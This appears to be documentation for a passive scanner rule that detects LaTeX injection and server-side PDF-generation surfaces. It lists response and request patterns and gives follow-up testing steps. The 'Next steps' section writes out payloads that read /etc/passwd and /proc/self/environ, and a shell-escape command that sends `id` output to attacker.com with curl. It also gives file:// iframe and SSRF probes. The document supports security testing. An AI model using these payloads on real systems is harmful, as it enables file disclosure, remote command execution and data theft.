# LaTeX Injection Surface

**ID:** `hunt-latex-injection-surface`
**Category:** Injection (Derived)
**Kind:** Passive
**Colour:** `#f59e0b`

## What it detects

Uses a four-pronged approach to identify LaTeX injection attack surface in PDF generation and document rendering endpoints.

**Prong A — Response: TeX error indicators:** Scans response bodies for TeX compiler names (`pdflatex`, `xelatex`, `lualatex`, `kpathsea`) and LaTeX compilation error messages (`! Undefined control sequence`, `! Emergency stop`, `LaTeX Error:`, `Runaway argument`, `.tex:<line>:` file references).

**Prong B — Response: PDF generation endpoint detection:** Detects `application/pdf` responses to POST requests (indicating server-side PDF generation) and PDF generator identification via `X-Generator` response headers (`wkhtmltopdf`, `WeasyPrint`, `Prince`).

**Prong C — Request: LaTeX control sequences in input:** Detects high-risk LaTeX file and command injection sequences in request parameters or body (`\input{`, `\include{`, `\write18{`, `\lstinputlisting{`, `\verbatiminput{`), `Content-Type: application/x-latex` requests, and parameters named `latex`, `tex`, `formula`, `math`, `source`, or `template` containing backslash commands.

**Prong D — Request: rendering endpoint path and math parameter patterns:** Detects requests to paths containing `/render`, `/compile`, `/pdf`, `/generate`, `/preview`, `/latex`, `/typeset` and query parameters `math=`, `equation=`, `formula=`.

References `skills/latex-injection/`.

## Detection criteria

**Prong A (response errors — High confidence):**
- `pdflatex`, `xelatex`, `lualatex`, `kpathsea` in response body
- `! Undefined control sequence`, `! Emergency stop`, `LaTeX Error:`, `Runaway argument`, `.tex:\d+:` in response body

**Prong B (PDF generation — Medium confidence):**
- `Content-Type: application/pdf` on a POST response
- `X-Generator: wkhtmltopdf/WeasyPrint/Prince` response header

**Prong C (request-based — High/Medium confidence):**
- `\input{`, `\include{`, `\write18{`, `\lstinputlisting{`, `\verbatiminput{` in request — High
- `Content-Type: application/x-latex` — High
- LaTeX-named parameter (`latex=`, `math=`, `formula=`) with backslash command value — Medium

**Prong D (rendering endpoint — Low confidence):**
- Path: `/render`, `/compile`, `/pdf`, `/generate`, `/preview`, `/latex`, `/typeset`
- Parameter: `math=`, `equation=`, `formula=`

## Signal output

- **Title:** `DETECT: LaTeX Compiler Name in Response`, `DETECT: LaTeX Compilation Error in Response`, `DETECT: PDF Generation Surface (POST Request)`, `DETECT: PDF Generation Surface (X-Generator: <name>)`, `DETECT: LaTeX File/Command Injection Sequence in Request`, `DETECT: LaTeX Content-Type in Request`, `DETECT: LaTeX-Named Parameter with Control Sequence in Request`, `DETECT: LaTeX/PDF Rendering Endpoint Pattern`
- **Reporter:** `openhunt-detect`
- **Dedup:** `detect:hunt-latex-injection-surface:<host>:<path>:<slug>` — separate finding per detection type

## False positive rate

**Prong A: Very low** — TeX compiler names and LaTeX-specific error prefixes (`! Undefined control sequence`, `LaTeX Error:`) are highly specific and do not appear in ordinary web application responses.

**Prong B: Low** — a PDF Content-Type on a POST response is a meaningful signal. `X-Generator` headers are accurate when present.

**Prong C: Very low** — `\write18{` and `\lstinputlisting{` in request input are essentially impossible as benign user data. LaTeX-named parameter detection may occasionally match non-LaTeX uses of a parameter named `formula` or `math`.

**Prong D: Low–Medium** — path and parameter names like `/pdf` or `formula=` are common but still useful triage signals for manual follow-up.

## Next steps

- **TeX compiler name / error confirmed:** Inject `\input{/etc/passwd}` into any text input field that feeds the PDF/document generator and trigger the endpoint. If the response includes file content, escalate to LFI.
- **Shell escape (RCE):** Test `\write18{id}` or `\immediate\write18{curl https://attacker.com/$(id | base64)}`. Shell escape is disabled by default in most configurations but is sometimes enabled for math rendering services.
- **Alternate read primitives:** `\lstinputlisting{/etc/passwd}`, `\verbatiminput{/etc/passwd}`, `\include{/proc/self/environ}`.
- **PDF generators (wkhtmltopdf, WeasyPrint, Prince):** These are not LaTeX-based but accept HTML — test `<iframe src="file:///etc/passwd">` and SSRF via external CSS `@import url(http://attacker.com/)` or JS `fetch`.
- **Error-based fingerprinting:** LaTeX error messages often include file paths — enumerate these to understand the server directory structure before attempting traversal.

## Community workflow overlap

None — no community Caido workflows cover LaTeX injection detection.
